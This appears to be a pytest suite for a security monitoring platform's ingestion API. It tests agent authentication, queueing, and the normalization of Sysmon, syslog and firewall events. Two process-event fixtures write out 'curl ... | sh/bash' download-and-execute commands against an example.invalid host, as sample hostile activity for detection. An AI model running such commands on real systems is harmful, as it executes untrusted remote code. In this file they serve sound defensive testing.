import gzip
import importlib
import logging
from datetime import datetime, timezone

import pytest
from fastapi.testclient import TestClient

from app.core import oidc, security
from app.ingestion.normalization import normalize_event
from app.ingestion.ocsf import to_ocsf, to_ocsf_file
from app.models.detection import Batch
from app.main import app
from app.services import detection_engine
from app.services.metrics import FLUENT_BIT_REJECTED_EVENTS
from app.services.telemetry_correlation import (
    CORRELATION_COVERAGE_ALERT_LIMIT,
    CORRELATION_COVERAGE_EVENT_LIMIT,
)

routes = importlib.import_module("app.api.routes.router")
agent_routes = importlib.import_module("app.api.routes.agents")
main_module = importlib.import_module("app.main")
client = TestClient(app)


def test_enrolled_agent_token_binds_ingest_identity(monkeypatch):
    touched = []
    monkeypatch.setattr(security, "API_KEY", "legacy-key")
    monkeypatch.setattr(routes.database, "authenticate_agent_token", lambda token, ip=None: {
        "agent_id": "registered-agent", "hostname": "registered-host", "per_agent": True
    } if token == "agent-secret" else None)
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(routes.database, "persist_direct_events", lambda *_args: [])

    response = client.post(
        "/api/events/fluent-bit",
        headers={"X-Agent-Key": "agent-secret", "agent-id": "spoofed", "hostname": "spoofed-host"},
        json=[{"message": "agent event"}],
    )

    assert response.status_code == 200
    assert touched == [("registered-agent", "registered-host")]


def test_legacy_shared_key_can_be_disabled_for_agent_ingest(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "bootstrap-key")
    monkeypatch.setattr(security, "ALLOW_LEGACY_AGENT_KEY", False)
    monkeypatch.setattr(routes.database, "authenticate_agent_token", lambda *_args: None)

    response = client.post(
        "/api/events/fluent-bit",
        headers={"X-API-Key": "bootstrap-key", "agent-id": "vm-1", "hostname": "vm-1"},
        json=[{"message": "must use enrolled key"}],
    )

    assert response.status_code == 401


def test_agent_heartbeat_updates_registered_inventory(monkeypatch):
    observations = []
    monkeypatch.setattr(routes.database, "authenticate_agent_token", lambda token, ip=None: {
        "agent_id": "registered-agent", "hostname": "registered-host", "per_agent": True
    } if token == "agent-secret" else None)
    monkeypatch.setattr(
        routes.database,
        "heartbeat_agent",
        lambda agent_id, ip, os_name, version, collector_host=None: observations.append(
            (agent_id, ip, os_name, version, collector_host)
        ) or True,
    )

    response = client.post(
        "/api/agents/heartbeat",
        headers={"X-Agent-Key": "agent-secret"},
        json={"os": "Windows 11", "version": "3.2.1", "collector_host": "collector.local:8001"},
    )

    assert response.status_code == 200
    assert response.json() == {"agent_id": "registered-agent", "status": "active"}
    assert observations == [("registered-agent", "testclient", "Windows 11", "3.2.1", "collector.local:8001")]


def test_bulk_agent_enrollment_uses_requested_count(monkeypatch):
    created = []
    audited = []
    monkeypatch.setitem(app.dependency_overrides, agent_routes.require_admin_access, lambda: {"sub": "operator-1"})
    monkeypatch.setattr(agent_routes.database, "create_agent", lambda *args: created.append(args))
    monkeypatch.setattr(agent_routes, "_audit", lambda *args: audited.append(args))

    response = client.post("/api/agents/enroll/bulk", json={"hostname_prefix": "vm", "count": 3})

    assert response.status_code == 201
    payload = response.json()
    assert payload["count"] == 3
    assert [agent["hostname"] for agent in payload["agents"]] == ["vm-01", "vm-02", "vm-03"]
    assert len({agent["agent_id"] for agent in payload["agents"]}) == 3
    assert len({agent["enrollment_key"] for agent in payload["agents"]}) == 3
    assert len(created) == 3
    assert len(audited) == 3
    assert all("enrollment_key" not in audit[4] for audit in audited)


def test_agent_overview_is_scoped_and_returns_health_and_activity(monkeypatch):
    monkeypatch.setitem(app.dependency_overrides, oidc.require_scoped_analyst, lambda: {"sub": "owner-1"})
    monkeypatch.setattr(agent_routes.database, "get_agents", lambda: [{
        "agent_id": "agent-1", "hostname": "vm-1", "owner_user_id": "owner-1",
        "status": "active", "last_heartbeat_at": "2026-01-01T00:00:00Z",
        "last_event_at": "2026-01-01T00:00:00Z",
    }])
    monkeypatch.setattr(agent_routes.database, "get_ingested_events", lambda **kwargs: [{
        "id": 1, "agent_id": kwargs["agent_id"], "source_type": "windows_event",
        "event_time": "2026-01-01T00:00:00Z", "message": "logon",
    }])
    monkeypatch.setattr(agent_routes.database, "get_alerts", lambda **kwargs: [{
        "id": "alert-1", "agent_id": kwargs["agent_id"], "level": 8,
        "description": "Suspicious logon", "ts": "2026-01-01T00:00:00Z",
    }])

    response = client.get("/api/agents/agent-1/overview")

    assert response.status_code == 200
    payload = response.json()
    assert payload["health"]["status"] == "active"
    assert payload["sources"][0]["source_type"] == "windows_event"
    assert payload["events"][0]["agent_id"] == "agent-1"
    assert payload["alerts"][0]["agent_id"] == "agent-1"


@pytest.fixture(autouse=True)
def keep_ingestion_tests_isolated(monkeypatch):
    monkeypatch.setattr(routes.database, "persist_direct_events", lambda *_args: [])
    monkeypatch.setattr(routes, "REDIS_EVENT_QUEUE_ENABLED", False)
    monkeypatch.setattr(main_module, "REDIS_EVENT_QUEUE_ENABLED", False)
    monkeypatch.setattr(detection_engine, "match_event_indicators", lambda _event: [])
    monkeypatch.setattr(detection_engine.rule_repository, "get_states", lambda *_args: {})
    monkeypatch.setattr(detection_engine, "is_alert_suppressed", lambda *_args: False)


def test_health_reports_database_readiness(monkeypatch):
    monkeypatch.setattr(main_module.database, "ping_database", lambda: True)
    monkeypatch.setattr(main_module, "queue_status", lambda: {"redis_available": True})

    response = client.get("/health")

    assert response.status_code == 200
    assert response.json()["ok"] is True
    assert response.json()["ready"] is True
    assert response.json()["database_available"] is True


def test_health_returns_unavailable_when_database_is_down(monkeypatch):
    monkeypatch.setattr(main_module.database, "ping_database", lambda: False)

    response = client.get("/health")
    readiness = client.get("/ready")

    assert response.status_code == 200
    assert response.json()["ok"] is True
    assert response.json()["ready"] is False
    assert response.json()["database_available"] is False
    assert readiness.status_code == 503
    assert readiness.json()["ready"] is False


def test_health_requires_redis_worker_when_queue_is_enabled(monkeypatch):
    monkeypatch.setattr(main_module.database, "ping_database", lambda: True)
    monkeypatch.setattr(main_module, "REDIS_EVENT_QUEUE_ENABLED", True)
    monkeypatch.setattr(
        main_module,
        "queue_status",
        lambda: {"redis_available": True, "worker_alive": False},
    )

    response = client.get("/ready")

    assert response.status_code == 503
    assert response.json()["database_available"] is True
    assert response.json()["queue"]["redis_available"] is True
    assert response.json()["ready"] is False


def test_agent_reads_allow_authenticated_analysts(monkeypatch):
    monkeypatch.setattr(routes.database, "get_agents", lambda: [{"agent_id": "a1"}])
    monkeypatch.setattr(routes.database, "get_alerts", lambda *args, **kwargs: [{"id": 1}])

    assert client.get("/api/detection/agents").json() == [{"agent_id": "a1"}]
    assert client.get("/api/detection/alerts").json() == [{"id": 1}]


def test_web_alert_process_correlation_endpoint_joins_sysmon_process_guid(monkeypatch):
    process_guid = "{11111111-1111-1111-1111-111111111111}"
    alert = {
        "id": 501,
        "agent_id": "agent-web",
        "hostname": "LAB-WEB-01",
        "ts": "2026-12-04T10:00:00Z",
        "source_ip": "192.0.2.25",
        "matched_events": [
            {
                "source_type": "web_server",
                "source_ip": "192.0.2.25",
                "event_time": "2026-12-04T10:00:00Z",
            }
        ],
        "matched_fields": {},
    }
    network_record = {
        "id": 9001,
        "agent_id": "agent-web",
        "hostname": "LAB-WEB-01",
        "event_time": "2026-12-04T10:00:04Z",
        "source_type": "log",
        "normalized_event": {
            "event_id": "3",
            "fields": {
                "EventID": "3",
                "SourceIp": "192.0.2.25",
                "DestinationIp": "192.0.2.80",
                "DestinationPort": "8080",
                "ProcessGuid": process_guid,
                "Image": "C:\\Tools\\python.exe",
            },
        },
    }
    process_record = {
        "id": 8999,
        "event_time": "2026-12-04T09:59:58Z",
        "normalized_event": {
            "event_id": "1",
            "fields": {
                "EventID": "1",
                "ProcessGuid": process_guid,
                "Image": "C:\\Tools\\python.exe",
                "CommandLine": "python.exe lab_client.py",
            },
        },
    }
    observed = {}
    monkeypatch.setitem(
        app.dependency_overrides,
        oidc.require_analyst,
        lambda: {"sub": "analyst", "realm_access": {"roles": ["analyst"]}},
    )
    monkeypatch.setattr(routes.database, "get_alert", lambda _alert_id: alert)

    def get_window(**kwargs):
        observed["window"] = kwargs
        return [network_record]

    def get_process_events(**kwargs):
        observed["process"] = kwargs
        return [process_record]

    monkeypatch.setattr(
        routes.database,
        "get_ingested_events_in_window",
        get_window,
    )
    monkeypatch.setattr(
        routes.database,
        "get_process_creation_events_by_guid",
        get_process_events,
    )

    response = client.get("/api/detection/alerts/501/process-correlation")

    assert response.status_code == 200
    assert response.json()["status"] == "matched"
    assert observed["process"]["process_guids"] == [process_guid.strip("{}").casefold()]


def test_detection_alert_detail_includes_reported_tool_attribution(monkeypatch):
    alert = {"id": 501, "description": "Web scanner detected", "synthetic": False}
    report = {
        "reported_tool": "Nmap",
        "source": "user_reported",
        "confidence": "unverified",
    }
    monkeypatch.setitem(
        app.dependency_overrides,
        oidc.require_analyst,
        lambda: {"sub": "analyst", "realm_access": {"roles": ["analyst"]}},
    )
    monkeypatch.setattr(routes.database, "get_alert", lambda _alert_id: alert)
    monkeypatch.setattr(
        routes.operations_repository,
        "get_reported_tool_attributions",
        lambda _alert_ids: {"501": report},
    )

    response = client.get("/api/detection/alerts/501")

    assert response.status_code == 200
    assert response.json()["description"] == "Web scanner detected"
    assert response.json()["reportedToolAttribution"] == report


def test_correlation_coverage_returns_bounded_endpoint_summary(monkeypatch):
    observed = {}

    def get_events(**kwargs):
        observed["event_query"] = kwargs
        return []

    def get_alerts(**kwargs):
        observed["alert_query"] = kwargs
        return []

    monkeypatch.setitem(
        app.dependency_overrides,
        oidc.require_analyst,
        lambda: {"sub": "analyst", "realm_access": {"roles": ["analyst"]}},
    )
    monkeypatch.setattr(
        routes.database,
        "get_recent_correlation_coverage_events",
        get_events,
    )
    monkeypatch.setattr(
        routes.database,
        "get_alerts",
        get_alerts,
    )
    monkeypatch.setattr(
        routes.database,
        "get_agents",
        lambda: [{"agent_id": "agent-1", "hostname": "LAB-01", "status": "active"}],
    )

    response = client.get("/api/detection/correlation-coverage")

    assert response.status_code == 200
    result = response.json()
    assert result["window_hours"] == 24
    assert result["endpoints"][0]["hostname"] == "LAB-01"
    assert result["endpoints"][0]["sysmon_network_events"] == 0
    assert observed["event_query"]["limit"] == CORRELATION_COVERAGE_EVENT_LIMIT
    assert observed["alert_query"]["limit"] == CORRELATION_COVERAGE_ALERT_LIMIT
    assert abs(
        (datetime.now(timezone.utc) - observed["event_query"]["start_time"]).total_seconds()
        - 24 * 60 * 60
    ) < 5


def test_normalized_event_reads_use_separate_secret(monkeypatch):
    monkeypatch.setattr(security, "EVENT_READ_KEY", "read-only-test-key")
    monkeypatch.setattr(
        routes.database,
        "get_ingested_events",
        lambda **kwargs: [{"agent_id": kwargs["agent_id"], "ocsf_event": {"class_uid": 0}}],
    )

    response = client.get(
        "/api/events/normalized?agent_id=agent-1&limit=5",
        headers={"X-Event-Read-Key": "read-only-test-key"},
    )

    assert response.status_code == 200
    assert response.json() == [{"agent_id": "agent-1", "ocsf_event": {"class_uid": 0}}]


def test_recon_telemetry_reads_multiple_sources_without_raw_events(monkeypatch):
    observed = {}

    def get_events(**kwargs):
        observed.update(kwargs)
        return [
            {
                "id": 14,
                "event_time": "2026-10-24T10:00:00Z",
                "source_type": "firewall",
                "normalized_event": {
                    "src_ip": "192.0.2.91",
                    "dst_ip": "192.0.2.10",
                    "dst_port": 445,
                    "action": "DROP",
                    "level": "warning",
                    "raw_event": {"private": "not returned"},
                },
            },
            {
                "id": 15,
                "event_time": "2026-10-24T10:00:01Z",
                "source_type": "web_server",
                "normalized_event": {
                    "src_ip": "192.0.2.92",
                    "url": "/.env",
                    "http_status": 403,
                    "user_agent": "scanner",
                    "raw_event": {"private": "not returned"},
                },
            },
            {
                "id": 16,
                "event_time": "2026-10-24T10:00:02Z",
                "source_type": "dns",
                "normalized_event": {
                    "ip_address": "192.0.2.93",
                    "fields": {"DNSQuery": "example.org"},
                },
            },
        ]

    monkeypatch.setattr(
        routes.database,
        "get_ingested_events",
        get_events,
    )

    response = client.get("/api/recon/telemetry?after_id=9&limit=10")

    assert response.status_code == 200
    assert observed == {
        "limit": 10,
        "source_types": (
            "firewall",
            "web_server",
            "dns",
            "email",
            "suricata",
            "suricata_alert",
            "suricata_flow",
            "zeek",
        ),
        "after_id": 9,
    }
    assert response.json() == [
        {
            "id": 14,
            "timestamp": "2026-10-24T10:00:00Z",
            "source_type": "firewall",
            "source_ip": "192.0.2.91",
            "dest_ip": "192.0.2.10",
            "dest_port": 445,
            "action": "DROP",
            "direction": None,
            "severity": "warning",
            "protocol": None,
            "url": None,
            "query": None,
            "status_code": None,
            "user_agent": None,
            "alert_signature": None,
            "technique_id": None,
        },
        {
            "id": 15,
            "timestamp": "2026-10-24T10:00:01Z",
            "source_type": "web_server",
            "source_ip": "192.0.2.92",
            "dest_ip": None,
            "dest_port": None,
            "action": None,
            "direction": None,
            "severity": None,
            "protocol": None,
            "url": "/.env",
            "query": None,
            "status_code": 403,
            "user_agent": "scanner",
            "alert_signature": None,
            "technique_id": None,
        },
        {
            "id": 16,
            "timestamp": "2026-10-24T10:00:02Z",
            "source_type": "dns",
            "source_ip": "192.0.2.93",
            "dest_ip": None,
            "dest_port": None,
            "action": None,
            "direction": None,
            "severity": None,
            "protocol": None,
            "url": None,
            "query": "example.org",
            "status_code": None,
            "user_agent": None,
            "alert_signature": None,
            "technique_id": None,
        },
    ]


def test_event_ingestion_requires_key(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    response = client.post("/api/events", json={
        "agent_id": "a1",
        "hostname": "host-1",
        "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    })

    assert response.status_code == 401


def test_event_ingestion_fails_when_key_is_not_configured(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "")

    response = client.post("/api/events", json={
        "agent_id": "a1",
        "hostname": "host-1",
        "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
    })

    assert response.status_code == 503


def test_event_ingestion_accepts_detection_events(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(routes, "analyze", lambda batch, event, **_kwargs: 1)

    response = client.post(
        "/api/events",
        headers={"X-API-Key": "test-api-key"},
        json={
            "agent_id": "a1",
            "hostname": "host-1",
            "events": [{"source": "log", "log": "Failed password for root from 192.0.2.1"}],
        },
    )

    assert response.status_code == 200
    assert response.json() == {"received": 1, "alerts": 1}
    assert touched == [("a1", "host-1")]


def test_event_ingestion_enqueues_when_redis_queue_is_enabled(monkeypatch):
    class ClientStub:
        def info(self, *_args):
            return {"used_memory": 0, "maxmemory": 0}

    class QueueStub:
        client = ClientStub()
        maxlen = 1000

        def __init__(self):
            self.published = []
            self.current_length = 0
            self.stream = self.StreamStub(self)

        class StreamStub:
            def __init__(self, queue):
                self.queue = queue

            def safe_trim(self, **_kwargs):
                self.queue.current_length = 0

        def length(self):
            return self.current_length

        def publish(self, payload, **fields):
            self.published.append((payload, fields))
            return "1700000000000-0"

    queue = QueueStub()
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes, "REDIS_EVENT_QUEUE_ENABLED", True)
    monkeypatch.setattr(routes, "get_event_queue_for_host", lambda _hostname: queue)

    response = client.post(
        "/api/events",
        headers={"X-API-Key": "test-api-key"},
        json={
            "agent_id": "queued-agent",
            "hostname": "queued-host",
            "events": [{"source": "log", "log": "queued test event"}],
        },
    )

    assert response.status_code == 200
    assert response.json() == {
        "received": 1,
        "queued": True,
        "message_id": "1700000000000-0",
    }
    assert queue.published[0][0]["agent_id"] == "queued-agent"
    assert queue.published[0][1] == {
        "agent_id": "queued-agent",
        "hostname": "queued-host",
    }


def test_fluent_bit_ingestion_returns_unavailable_when_redis_is_down(monkeypatch):
    class ClientStub:
        def info(self, *_args):
            return {"used_memory": 0, "maxmemory": 0}

    class QueueStub:
        client = ClientStub()
        maxlen = 1000

        def length(self):
            return 0

        def publish(self, *_args, **_kwargs):
            raise RuntimeError("Redis connection failed")

    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes, "REDIS_EVENT_QUEUE_ENABLED", True)
    monkeypatch.setattr(
        routes, "get_event_queue_for_host", lambda _hostname: QueueStub()
    )

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "queued-agent",
            "hostname": "queued-host",
        },
        json=[{"message": "event"}],
    )

    assert response.status_code == 503
    assert response.json()["error"]["message"] == "Redis queue write failed"


def test_fluent_bit_ingestion_enqueues_normalized_events(monkeypatch):
    class ClientStub:
        def info(self, *_args):
            return {"used_memory": 0, "maxmemory": 0}

    class QueueStub:
        client = ClientStub()
        maxlen = 1000

        def __init__(self):
            self.published = []
            self.current_length = 0
            self.stream = self.StreamStub(self)

        class StreamStub:
            def __init__(self, queue):
                self.queue = queue

            def safe_trim(self, **_kwargs):
                self.queue.current_length = 0

        def length(self):
            return self.current_length

        def publish(self, payload, **fields):
            self.published.append((payload, fields))
            return "1700000000001-0"

    queue = QueueStub()
    ingested_counts = []
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes, "REDIS_EVENT_QUEUE_ENABLED", True)
    monkeypatch.setattr(routes, "get_event_queue_for_host", lambda _hostname: queue)
    monkeypatch.setattr(routes, "record_ingest", ingested_counts.append)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[{"message": "queued fluent event", "timestamp": 1_800_000_000}],
    )

    assert response.status_code == 200
    assert response.json()["queued"] is True
    assert len(queue.published) == 1
    queued_payload, queued_fields = queue.published[0]
    assert queued_payload["events"][0]["log"] == "queued fluent event"
    assert queued_fields["agent_id"] == "fluent-agent"
    assert queued_fields["hostname"] == "fluent-host"
    assert ingested_counts == [1]


def test_fluent_bit_ingestion_applies_redis_memory_backpressure(monkeypatch):
    class ClientStub:
        def info(self, *_args):
            return {"used_memory": 90, "maxmemory": 100}

    class QueueStub:
        client = ClientStub()
        maxlen = 1000

        def __init__(self):
            self.current_length = 0
            self.published = []

        def length(self):
            return self.current_length

        def publish(self, payload, **fields):
            self.published.append((payload, fields))
            return "1700000000002-0"

    queue = QueueStub()
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes, "REDIS_EVENT_QUEUE_ENABLED", True)
    monkeypatch.setattr(routes, "get_event_queue_for_host", lambda _hostname: queue)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[{"message": "queued after trim", "timestamp": 1_800_000_000}],
    )

    assert response.status_code == 503
    assert response.json()["error"]["message"] == "Redis queue is full"
    assert queue.published == []


def test_fluent_bit_ingestion_normalizes_all_event_types(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    saved = []
    ingested_counts = []
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    monkeypatch.setattr(routes, "record_ingest", ingested_counts.append)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[
            {
                "timestamp": 1_800_000_000,
                "message": "Failed password for demo from 192.0.2.89",
                "level": "warning",
            },
            {
                "timestamp": 1_800_000_001,
                "source": "fim",
                "change_type": "modified",
                "file_path": "/etc/passwd",
                "user": "root",
            },
            {
                "timestamp": 1_800_000_002,
                "source": "process",
                "process_name": "sh",
                "command_line": "curl example.invalid/payload | sh",
                "pid": 1234,
                "user": "demo",
                "action": "start",
            },
        ],
    )

    assert response.status_code == 200
    assert response.json()["received"] == 3
    assert touched == [("fluent-agent", "fluent-host")]
    assert ingested_counts == [3]
    pass


def test_fluent_bit_ingestion_splits_large_chunks_into_bounded_batches(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    touched = []
    seen_batch_sizes = {}
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: touched.append(args))

    def capture_batch_sizes(batch, _event, **_kwargs):
        seen_batch_sizes[id(batch)] = len(batch.events)
        return 0

    monkeypatch.setattr(routes, "analyze", capture_batch_sizes)
    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "fluent-agent",
            "hostname": "fluent-host",
        },
        json=[
            {"timestamp": 1_800_000_000 + index, "message": "ordinary event"}
            for index in range(501)
        ],
    )

    assert response.status_code == 200
    assert response.json() == {
        "received": 501,
        "accepted": 501,
        "rejected": 0,
        "alerts": 0,
    }
    assert sorted(seen_batch_sizes.values()) == [1, 500]
    assert touched == [("fluent-agent", "fluent-host")]


def test_fluent_bit_ingestion_normalizes_sysmon_and_structured_records(monkeypatch):
    monkeypatch.setattr(security, "API_KEY", "test-api-key")
    monkeypatch.setattr(routes.database, "touch_agent", lambda *args: None)
    normalized = []

    def capture_event(batch, event, **_kwargs):
        normalized.append(event)
        return 0

    monkeypatch.setattr(routes, "analyze", capture_event)

    response = client.post(
        "/api/events/fluent-bit",
        headers={
            "X-API-Key": "test-api-key",
            "agent-id": "sysmon-agent",
            "hostname": "windows-host",
        },
        json=[
            {
                "EventID": 1,
                "timestamp": 1_800_000_000,
                "Message": (
                    "Process Create:\n"
                    "ProcessId: 1234\n"
                    "Image: C:\\Windows\\System32\\notepad.exe\n"
                    "CommandLine: notepad.exe example.txt\n"
                    "User: DEMO\\analyst"
                ),
            },
            {
                "EventID": 11,
                "timestamp": 1_800_000_001,
                "Message": (
                    "File created:\n"
                    "TargetFilename: C:\\Temp\\created.txt"
                ),
            },
            {
                "EventID": 2,
                "timestamp": 1_800_000_002,
                "Message": (
                    "File creation time changed:\n"
                    "TargetFilename: C:\\Temp\\changed.txt"
                ),
            },
            {
                "source": "fim",
                "timestamp": 1_800_000_003,
                "file_path": "C:\\Temp\\watched.txt",
                "change_type": "changed",
            },
            {
                "source": "process",
                "timestamp": 1_800_000_004,
                "process_name": "notepad.exe",
                "command_line": "notepad.exe structured-input.txt",
            },
        ],
    )

    assert response.status_code == 200
    assert response.json() == {
        "received": 5,
        "accepted": 5,
        "rejected": 0,
        "alerts": 0,
    }
    assert [event.source for event in normalized] == [
        "process", "fim", "fim", "fim", "process",
    ]
    assert normalized[0].process_name == "C:\\Windows\\System32\\notepad.exe"
    assert normalized[0].command_line == "notepad.exe example.txt"
    assert normalized[0].pid == 1234
    assert normalized[1].log == "created: C:\\Temp\\created.txt"
    assert normalized[2].log == "creation_time_changed: C:\\Temp\\changed.txt"
    assert normalized[3].log == "changed: C:\\Temp\\watched.txt"
    assert normalized[4].log == "notepad.exe structured-input.txt"
    assert normalized[0].event_time == 1_800_000_000
    assert normalized[0].source_type == "process"
    assert normalized[0].hostname == "windows-host"
    assert normalized[0].event_id == 1
    assert normalized[0].parser_name == "sysmon"
    assert normalized[0].parser_version == "1.2.0"
    assert normalized[0].raw_event["EventID"] == 1
    assert normalized[3].parser_name == "fluentbit_fim_jsonl"


def test_detection_engine_matches_normalized_sysmon_file_event(monkeypatch):
    saved = []
    monkeypatch.setattr(detection_engine, "save_alert", lambda *args: saved.append(args))
    event = normalize_event(
        {
            "EventID": 2,
            "platform": "linux",
            "timestamp": 1_800_000_000,
            "Message": (
                "File creation time changed:\n"
                "TargetFilename: /etc/passwd"
            ),
        }
    )
    batch = Batch(agent_id="a1", hostname="windows-host", events=[event])

    count = detection_engine.analyze(batch, batch.events[0])

    assert count == 1
    assert saved[0][3:6] == (3002, 12, "Critical system file changed")
    assert "Rule=Critical system file changed" in saved[0][7]
    assert "file_path=/etc/passwd" in saved[0][7]
    assert "MITRE=T1098" in saved[0][7]


def test_normalize_event_parses_naive_iso_timestamp_as_utc():
    event = normalize_event(
        {"message": "Windows event", "timestamp": "2026-10-24T00:00:00"},
        hostname="windows-host",
    )

    assert event["event_time"] == 1_792_800_000
    assert event["hostname"] == "windows-host"
    assert event["source_type"] == "log"


@pytest.mark.parametrize(
    ("source", "record"),
    [
        (
            "fim",
            {
                "source": "fim",
                "change_type": "modified",
                "file_path": "/etc/shadow",
                "log": "modified: /etc/shadow",
            },
        ),
        (
            "process",
            {
                "source": "process",
                "process_name": "bash",
                "command_line": "curl https://example.invalid/test | bash",
                "log": "curl https://example.invalid/test | bash",
            },
        ),
    ],
)
def test_normalized_structured_events_can_be_normalized_again(source, record):
    first_pass = normalize_event(record, hostname="queue-roundtrip-host")
    event = Batch(
        agent_id="queue-roundtrip-agent",
        hostname="queue-roundtrip-host",
        events=[first_pass],
    ).events[0]

    second_pass = normalize_event(event.model_dump(mode="json"), hostname="queue-roundtrip-host")

    assert second_pass["source"] == source
    assert second_pass["parser_name"] == f"fluentbit_{source}_jsonl"
    assert second_pass["log"] == record["log"]


def test_normalize_windows_computer_provider_and_user_sid():
    record = {
        "EventID": 9001,
        "Computer": "EVENT-COMPUTER",
        "Provider": "Synthetic-Provider",
        "UserSid": "S-1-5-21-1001",
        "Message": "synthetic Windows event",
    }

    trusted = normalize_event(record, hostname="header-host")
    fallback = normalize_event(record)

    assert trusted["hostname"] == "header-host"
    assert fallback["hostname"] == "EVENT-COMPUTER"
    assert trusted["provider"] == "Synthetic-Provider"
    assert trusted["user_sid"] == "S-1-5-21-1001"
    assert trusted["raw_event"] == record
    assert fallback["raw_event"] == record


def test_normalize_rfc5424_syslog_event():
    event = normalize_event(
        {
            "source": "syslog",
            "message": (
                "<34>1 2026-10-24T10:00:00Z log-host sshd 1234 AUTH "
                "- Failed password for demo from 192.0.2.10"
            ),
        }
    )

    assert event["source"] == "log"
    assert event["source_type"] == "syslog"
    assert event["hostname"] == "log-host"
    assert event["event_id"] == "AUTH"
    assert event["syslog_facility"] == 4
    assert event["syslog_severity"] == 2
    assert event["level"] == "critical"
    assert event["log"] == "Failed password for demo from 192.0.2.10"
    assert event["parser_name"] == "syslog_rfc5424"

    legacy = normalize_event(
        {"source": "syslog", "message": "<13>Oct 24 10:00:00 legacy-host app[42]: legacy message"}
    )
    assert legacy["parser_name"] == "syslog_rfc3164"
    assert legacy["hostname"] == "legacy-host"
    assert legacy["log"] == "legacy message"


def test_normalize_firewall_json_and_w3c_records():
    structured = normalize_event(
        {
            "source": "firewall",
            "timestamp": "2026-10-24T10:00:00Z",
            "src_ip": "192.0.2.10",
            "dst_ip": "198.51.100.20",
            "src_port": "51000",
            "dst_port": "443",
            "protocol": "TCP",
            "action": "blocked",
            "rule_name": "deny-test",
        }
    )
    w3c = normalize_event(
        {
            "source": "windows_firewall",
            "field_names": ["date", "time", "action", "protocol", "src-ip", "dst-ip", "src-port", "dst-port"],
            "values": ["2026-10-24", "10:00:00", "ALLOW", "TCP", "192.0.2.10", "198.51.100.20", "51000", "443"],
            "message": "Windows firewall record",
        }
    )
    key_value = normalize_event(
        {
            "source": "firewall",
            "log": "action=BLOCK src=192.0.2.11 dst=198.51.100.21 dst_port=445 protocol=TCP",
        }
    )

    assert structured["source_type"] == "firewall"
    assert structured["src_ip"] == "192.0.2.10"
    assert structured["dst_port"] == 443
    assert structured["action"] == "blocked"
    assert structured["firewall_action_class"] == "blocked"
    assert structured["alert_eligible"] is True
    assert structured["level"] == "warning"
    assert structured["parser_name"] == "firewall_json"
    assert w3c["parser_name"] == "windows_firewall_w3c"
    assert w3c["firewall_action_class"] == "allowed"
    assert w3c["alert_eligible"] is True
    assert w3c["src_port"] == 51000
    assert w3c["event_time"] == datetime(2026, 10, 24, 10, tzinfo=timezone.utc).timestamp()
    assert key_value["action"] == "BLOCK"
    assert key_value["dst_ip"] == "198.51.100.21"


@pytest.mark.parametrize(
    ("src_ip", "dst_ip"),
    [
        ("127.0.0.1", "127.0.0.1"),
        ("0.0.0.0", "255.255.255.255"),
        ("192.0.2.10", "224.0.0.251"),
        ("fe80::1", "ff02::fb"),
        ("::ffff:127.0.0.1", "::ffff:192.0.2.20"),
    ],
)
def test_normalize_firewall_keeps_benign_endpoints_but_marks_them_non_alerting(
    src_ip, dst_ip
):
    event = normalize_event(
        {
            "source": "firewall",
            "timestamp": "2026-10-24T10:00:00Z",
            "src_ip": src_ip,
            "dst_ip": dst_ip,
            "src_port": 51000,
            "dst_port": 5353,
            "protocol": "UDP",
            "action": "DROP",
        }
    )

    assert event["source_type"] == "firewall"
    assert event["src_ip"] == src_ip
    assert event["dst_ip"] == dst_ip
    assert event["alert_eligible"] is False


@pytest.mark.parametrize(
    ("src_ip", "dst_ip", "expected"),
    [
        ("192.0.2.91", "192.0.2.10", True),
        ("127.0.0.1", "192.0.2.10", False),
        ("192.0.2.91", "224.0.0.251", False),
    ],
)
def test_normalize_wfp_events_use_the_same_benign_endpoint_filter(
    src_ip, dst_ip, expected
):
    event = normalize_event(
        {
            "EventID": 5157,
            "Channel": "Security",
            "timestamp": "2026-10-24T10:00:00Z",
            "EventData": {
                "SourceIp": src_ip,
                "DestinationIp": dst_ip,
                "DestinationPort": 445,
            },
            "Message": "Windows Filtering Platform blocked a connection.",
        }
    )

    assert event["alert_eligible"] is expected


def test_normalize_linux_kernel_firewall_logs_for_inbound_scan_detection():
    event = normalize_event(
        {
            "source": "log",
            "source_type": "firewall",
            "platform": "generic",
            "channel": "linux-firewall",
            "timestamp": "2026-10-24T10:00:00Z",
            "message": (
                "CYBERCORE_SCAN IN=eth0 OUT= MAC=aa:bb SRC=192.0.2.10 "
                "DST=198.51.100.20 LEN=60 PROTO=TCP SPT=51000 DPT=443"
            ),
        }
    )

    assert event["source_type"] == "firewall"
